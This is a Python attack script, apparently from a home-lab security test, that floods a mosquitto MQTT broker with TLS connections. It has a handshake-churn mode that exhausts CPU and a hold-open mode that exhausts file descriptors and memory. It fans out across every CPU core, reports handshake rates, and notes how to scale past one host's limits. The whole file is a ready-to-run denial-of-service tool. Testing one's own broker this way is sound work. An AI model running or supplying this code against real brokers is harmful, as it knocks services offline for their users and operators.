#!/usr/bin/env python3
"""connection_exhaustion.py — LAB USE ONLY. Runs on Mac, targets Pi mosquitto.

Vector 1/4: TLS connection exhaustion (MQTT 3.1.1).

Two modes:
  CHURN (CHURN=True)  — connect/disconnect as fast as possible from many
     processes x threads. Each attempt pays a full TLS handshake + MQTT CONNECT
     (so the broker runs the dynsec auth / role lookup), then drops. Targets CPU.
  HOLD  (CHURN=False) — open many connections and keep them open, never reading.
     Targets file descriptors / memory. mosquitto.conf sets no max_connections.

Why multiprocessing (improvement #1): handshake crypto is CPU-bound on BOTH ends.
Python releases the GIL during the OpenSSL handshake, so threads already overlap
some, but spreading across OS processes removes GIL contention on the per-attempt
Python work and lets the attacker drive every core.

Pre-authorization in spirit: the handshake cost is paid before any topic ACL is
consulted, so guest's locked-down topic permissions are irrelevant here.

Password (improvement #2): read from $MQTT_GUEST_PASSWORD or prompted; never stored.
Stats (improvement #4): per-process attempts/ok/failed and handshakes/sec.
Preflight (improvement #3): one MQTT 3.1.1 CONNACK check before the swarm starts.
"""

import getpass
import os
import signal
import ssl
import sys
import threading
import time
from multiprocessing import Event, Process

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

CHURN            = True                       # True: handshake flood; False: hold
PROCESSES        = (os.cpu_count() or 4) * 2  # OS processes (use every core)
WORKERS_PER_PROC = 40                         # churn: reconnect threads per process
CONNS_PER_PROC   = 50                         # hold: connections held per process
KEEPALIVE        = 3600                       # hold: high so sockets need no PINGREQ
STATS_INTERVAL   = 5                          # seconds between per-process stats


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1) ───────────────────────────────────
def preflight(password):
    """Verify TLS + authentication (CONNACK) once before launching the swarm.
    This vector neither publishes nor subscribes, so CONNACK is all there is to
    check; c.connect()'s return value only reflects the socket, so the reason
    code is read from the callback."""
    state = {"conn": None}
    got = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        got.set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not got.wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── CHURN WORKER (lean: connect -> disconnect, no network loop) ───────────
def _churn_worker(password, stop, stats):
    while not stop.is_set():
        stats["attempts"] += 1
        c = None
        try:
            c = make_client("", password)       # empty id -> broker assigns, no clash
            c.connect(HOSTNAME, PORT, keepalive=10)
            stats["ok"] += 1
        except Exception:
            stats["failed"] += 1
            time.sleep(0.05)                    # backoff so a dead broker won't spin hot
        finally:
            if c is not None:
                try:
                    c.disconnect()
                except Exception:
                    pass


def _run_churn(proc_index, password, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)   # Ctrl+C handled by main
    stats = [dict(attempts=0, ok=0, failed=0) for _ in range(WORKERS_PER_PROC)]
    for s in stats:
        threading.Thread(target=_churn_worker, args=(password, stop, s),
                         daemon=True).start()
    print(f"[proc {proc_index}] {WORKERS_PER_PROC} churn workers running.",
          file=sys.stderr, flush=True)
    last_t, last_ok = time.monotonic(), 0
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        a = sum(s["attempts"] for s in stats)
        ok = sum(s["ok"] for s in stats)
        f = sum(s["failed"] for s in stats)
        now = time.monotonic()
        rate = (ok - last_ok) / (now - last_t) if now > last_t else 0
        print(f"[proc {proc_index}] attempts={a} ok={ok} failed={f} "
              f"handshakes/s={rate:.0f}", file=sys.stderr, flush=True)
        last_t, last_ok = now, ok


# ── HOLD WORKER (open a batch of connections, never read, keep open) ──────
def _run_hold(proc_index, password, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    clients = []
    for _ in range(CONNS_PER_PROC):
        if stop.is_set():
            break
        try:
            c = make_client("", password)
            c.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
            clients.append(c)       # no loop: socket held, CONNACK left unread
        except Exception as e:
            print(f"[proc {proc_index}] open error: {type(e).__name__}: {e}",
                  file=sys.stderr, flush=True)
    print(f"[proc {proc_index}] holding {len(clients)} connections.",
          file=sys.stderr, flush=True)
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
    for c in clients:
        try:
            c.disconnect()
        except Exception:
            pass


# ── MAIN ────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    password = get_password()
    per_proc = WORKERS_PER_PROC if CHURN else CONNS_PER_PROC
    total = PROCESSES * per_proc
    mode = "CHURN (handshake flood)" if CHURN else f"HOLD ({total} conns)"

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target   : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Mode     : {mode}", file=sys.stderr, flush=True)
    print(f" Fan-out  : {PROCESSES} procs x {per_proc}/proc = {total}",
          file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(password):
        print("[ABORT] Fix network / cert / credentials.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    target = _run_churn if CHURN else _run_hold
    procs = [Process(target=target, args=(i, password, stop)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] {PROCESSES} processes up. Ctrl+C to stop.", file=sys.stderr, flush=True)
    # For counts past one host's `ulimit -n`, raise it or spread over machines.
    try:
        while any(p.is_alive() for p in procs):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
        stop.set()
    for p in procs:
        p.join(timeout=10)
        if p.is_alive():
            p.terminate()
